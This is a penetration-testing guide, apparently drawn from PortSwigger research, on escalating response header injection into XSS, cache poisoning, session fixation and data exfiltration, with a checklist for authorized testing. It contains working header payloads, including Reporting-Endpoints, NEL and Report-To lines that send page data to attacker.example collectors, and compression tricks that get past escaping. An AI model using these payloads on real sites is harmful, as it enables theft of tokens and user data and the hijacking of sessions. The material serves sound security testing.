---
title: Response header injection escalation testing
---

# Response header injection escalation testing

Source: PortSwigger Research, ["What damage can you do with response header injection?"](https://portswigger.net/research/response-header-injection) (Gareth Heyes, 2026-12-17, feed sha 35dc12db), with the linked tools and PortSwigger Web Security Academy final PoC. A response header injection is usually triaged as low impact. The browser primitives below turn one injected header into secret exfiltration, cache poisoning, session fixation, a multi-decade request logger, and XSS through a correctly escaped body.

Use this battery on any authorized target where attacker-controlled input reaches a response header without solid CRLF filtering: `Location` and redirect targets, `Link`, download filenames, forwarded headers, cache headers, and any reflection the app writes into a header line.

## 1. Firefox bare-LF splitting (filters that only block CRLF)

Firefox splits header lines on a bare `\n`, with or without a preceding `\r` (`netwerk/protocol/http/nsHttpTransaction.cpp`), and silently skips malformed lines. A filter that only looks for `\r\n` lets this through:

```
%0aContent-Type:%20text/html%0a%0a<script>alert(document.domain)</script>
```

You get a new `Content-Type`, an empty line, and a body you control. HTTP/1.1 only: HTTP/2 and HTTP/3 reject newlines in header values.

Rule: for every header-writing sink, test `%0a` alone, `%0d%0a`, and mixed encodings before concluding the injection is dead. The bare-LF variant is a Firefox-only primitive, so confirm in Firefox and report the browser.

## 2. Firefox Link stylesheet with a data: URL

Firefox still honours a stylesheet supplied through the `Link` header, and the URL can be a `data:` URL:

```
Link: <data:text/css,html:after{content:"PWND!";font-size:400px;color:red;}>; rel="StyleSheet"
```

That is CSS injection from a single header. Anything CSS can do is on the table: exfiltration through attribute selectors, UI redressing, and the Frag tool by the author.

Rule: when a response header injection reaches any browser, try a `Link: <data:text/css,...>; rel="StyleSheet"` header and check whether the page renders your rules. Do not stop at content spoofing.

## 3. Safari Clear-Site-Data session fixation

`Set-Cookie` alone often fails as session fixation: the victim's existing cookie survives if its path is more specific, a host-only cookie survives a broader `Domain=`, and `localStorage` tokens are untouched. `Clear-Site-Data` wipes the state first:

```
https://app.example.com/redirect?next=%0d%0aClear-Site-Data:%20%22cookies%22,%20%22storage%22%0d%0aSet-Cookie:***;%20Secure;%20HttpOnly;%20SameSite=Lax
```

The victim receives a `Clear-Site-Data: "cookies", "storage"` plus your cookie, gets logged out and cleared, then logs in again. If the app keeps the same session ID across login, your pre-login session becomes an authenticated session. If it rotates the ID, the victim works inside your account and the credentials they type are visible to you (login CSRF).

Details: Safari only honours `Clear-Site-Data` over HTTPS, and values must be quoted. Because clearing and cookie storage happen in Safari's network process, the reliable variant uses two responses: one sends `Clear-Site-Data`, a second request or sibling subdomain sets the cookie.

Rule: session fixation findings need the state-clearing header, the fresh cookie, and a login step. Report the login-CSRF window when the app rotates session IDs on login.

## 4. Chrome No-Vary-Search turns reflected XSS into stored XSS

Chrome's HTTP cache keys responses by exact URL, but `No-Vary-Search` tells the cache which query parameters to ignore when matching a later request (`net/http/http_no_vary_search_data.cc`), and it is on by default.

Inject `No-Vary-Search: params` together with `Cache-Control: max-age=...`. That single response is then served from Chrome's disk cache for the same path with any query string, survives a browser restart, and both the key and the payload come back without the server seeing the request again. A reflected XSS becomes stored.

Caveat: the cache key includes whether the navigation was a cross-site top-level navigation. Plant the entry with a cross-site navigation and it is poisoned for later visits from other sites (social links, email). Typed-in and same-site visits are unaffected.

Rule: look for a cacheable HTML response with a reflected XSS, then add the header pair and confirm the cached payload is served after a restart. Report cache poisoning when the entry is shared, and reflected XSS becoming stored when the victim lands across origins.

## 5. Reporting headers exfiltrate data from the page

If you control response headers you control where reports go. Start with:

```
Reporting-Endpoints: ep="https://attacker.example/collect"
```

### CSP Report-Only with report-sample

```
Content-Security-Policy-Report-Only: script-src 'none' 'report-sample'; report-to ep
```

Nothing is blocked, but every inline script and event handler reports its first 40 characters, which is often the secret itself (`var csrfToken="CSRF-INLINE-SECRET-42"`, `doSecret('HANDLER-SECRET-77')`).

### Trusted Types report-only

```
Content-Security-Policy-Report-Only: require-trusted-types-for 'script'; script-src 'report-sample' 'unsafe-inline'; report-to ep
```

Chrome, Firefox and Safari report every string the page's own code passes to a DOM sink: the sink name plus the first 40 characters, from runtime API data (innerHTML with account emails, eval strings, setTimeout strings). No XSS is needed; single-page apps that render with innerHTML leak a steady stream of user data.

### Every request via Connection-Allowlist

```
Connection-Allowlist-Report-Only: ();report-to=ep
```

Chrome reports every connection the page makes (images, scripts, fetches, form posts, WebSockets), with the full request URL and the full document URL including its query string. Report-only blocks nothing. Reports need HTTPS for both the page and the endpoint, and the upload is a cross-origin request with a CORS preflight that the page's own allowlist does not block.

### A request logger that lasts about 68 years: NEL

Network Error Logging persists a policy for the origin in the browser. One injected response carrying NEL and Report-To causes the browser to POST a JSON report to your collector for every matching request to that origin, on any page, without the header being present again:

```
Report-To: {"group":"collect","max_age":2147483647,"endpoints":[{"url":"https://collector.attacker.example/nel"}]}
NEL: {"report_to":"collect","max_age":2147483647,"include_subdomains":false,"success_fraction":1.0,"failure_fraction":1.0}
```

- `max_age: 2147483647` is the largest signed 32-bit value Chrome accepts (about 68 years). Report-To's `max_age` must also be long enough or the endpoint group expires first.
- `success_fraction: 1.0` reports every successful request. The default is 0.0, which only reports failures.
- Reports contain the full request URL with query string, referrer, method, status code, server IP, protocol, timing and user agent. No request bodies or cookies, but query-string tokens (reset tokens, access tokens) are common.
- Requirements: the response carrying the headers must be HTTPS with no certificate errors and not through a proxy; the collector must be HTTPS and answer the CORS preflight.
- The policy persists across browser restarts, and is cleared by the site's own NEL header, `max_age=0`, Clear-Site-Data, or by clearing browsing data.

Rule: one response header injection on an HTTPS origin should be tested for the NEL persistence leg. In practice few sites (mostly Cloudflare-hosted ones) send NEL, so the injected policy can survive for the full browser lifetime.

## 6. Compression breaks correctly escaped bodies: Content-Encoding XSS

`htmlspecialchars`-style escaping is applied to the compressed bytes if you inject `Content-Encoding: gzip` or `br`, and a compressed stream does not need to contain any of `<`, `>`, `"`, `'` or `&`. Chrome's decoders are forgiving (`net/filter/`): gzip never checks CRC or length, ignores data after the stream ends; brotli ignores trailing data and has no magic bytes or checksum; deflate tries zlib then falls back to raw deflate; cut-off gzip/deflate streams are accepted if what is there decodes.

### Brotli at the start of the body

When the reflection is the first thing in the body, a brotli encoder can search the format's free choices (window size, Huffman code shapes, distance parameters) until no forbidden byte appears in the stream. For `<script>alert(1)</script>` a 43-byte stream exists; inject `Content-Encoding: br`, reflect it through the escaping, and Chrome decodes `<script>alert(1)</script>` while the server's trailing HTML is ignored.

Limits: the stream must start the body; a leading `<` is fatal to brotli; and PHP 8.1+ `htmlspecialchars` uses `ENT_SUBSTITUTE`, converting high bytes to U+FFFD and destroying the stream. Works where the escaping function leaves high bytes alone.

### Deflate with a fixed escaping JSON prefix

Real target shape:

```php
<?php header("Content-Encoding: deflate"); ?>
{"data":"<?= htmlspecialchars($_GET['x']) ?>"}
```

The server's `{"data":"` prefix is part of the compressed stream. `{"` is not a zlib header, so Chrome falls back to raw deflate: `{` starts a final fixed-Huffman block, the rest of the prefix decodes as junk and stops partway through a copy instruction, and the attacker's input continues the stream.

Constraints: every byte must survive `htmlspecialchars` (0x00 to 0x7F except the five escaped characters; control characters pass). In fixed Huffman coding ASCII characters are 8 bits, so in a run of consecutive characters bit 7 of every output byte comes from the same bit of every code; `alert` fits at one alignment; `(` and digits are impossible at that alignment; an `r` in an attribute name can never be followed by `=`. The attacker varies the payload to vary alignment and content:

- Bytes above 0x9F are 9-bit codes and shift alignment; they are harmless as junk attribute names inside a tag or in JavaScript comments.
- U+00A0 and U+2028 are JavaScript whitespace and shift alignment inside unquoted event handlers.
- Template literal line continuations: a backslash plus U+2028 inside a template literal is removed, so `alert\<U+2028>1` still alerts 1.
- Deflate copy instructions: write a dictionary of chunks (`onerror`, `r=x`, `lert`) into harmless free text, then copy them into payload positions where literals cannot go.
- Use `<img src onerror>`: an empty `src` fires the error event, no `src=x` needed.

A search that tracks bit alignment, learns the prefix by reflection, completes the unfinished copy instruction, and verifies the body exactly as Chrome decodes it produced a 90-byte `x` that `htmlspecialchars` leaves unchanged, and Chrome renders `<img src onerror=alert(1)>`. Prefixes that work include `{"data":"`, `{"q":"?`, `["`, `callback({"q":"` and `Result:`. Pretty-printed JSON with a newline after `{`, or a space after the colon, breaks it; the newline decodes as end-of-block.

### Content-Type override rules in Chrome

Chrome does not keep the first `Content-Type` header. It joins every one into a single comma-separated string and uses the last value it can parse, so an injected `Content-Type: text/html` after the server's own wins. If your line lands before the server's, inject `Content-Type: text/html;x="` so the server's later `application/json` is swallowed into an unclosed parameter value. If the page is already HTML but correctly escaped, inject the same type with a charset such as ISO-2022-JP, which carries over to the server's matching value and can break its escaping.

## Operator checklist

- [ ] Test bare `%0a` header splitting in Firefox; confirm the injected body parses.
- [ ] Try a `Link: <data:text/css,...>; rel="StyleSheet"` CSS injection header.
- [ ] Try `Clear-Site-Data: "cookies", "storage"` plus `Set-Cookie` on Safari over HTTPS, then replay the login.
- [ ] Try `No-Vary-Search: params` plus a long `Cache-Control` on a cacheable reflected-XSS page; reload and restart.
- [ ] Try `Reporting-Endpoints` with CSP `report-sample`, Trusted Types report-only, `Connection-Allowlist-Report-Only: ()`, and the persistent NEL plus Report-To pair.
- [ ] Try `Content-Encoding: br` at body start and `Content-Encoding: deflate` with a reflecting prefix; verify decode with the browser's exact decoder.
- [ ] Try the `Content-Type` last-parseable override and the `;x="` and ISO-2022-JP charset variants.

## Validation boundary

Use an owned lab application with a controllable reflection point and a marker payload; point any reporting collector at an owned HTTPS endpoint. Do not plant cache entries or NEL policies on production origins you do not own, send reports containing real user data, or serve real form flows. Keep payloads to marker dialogs and canary tokens, then report the browser, header line, and the primitive reached.
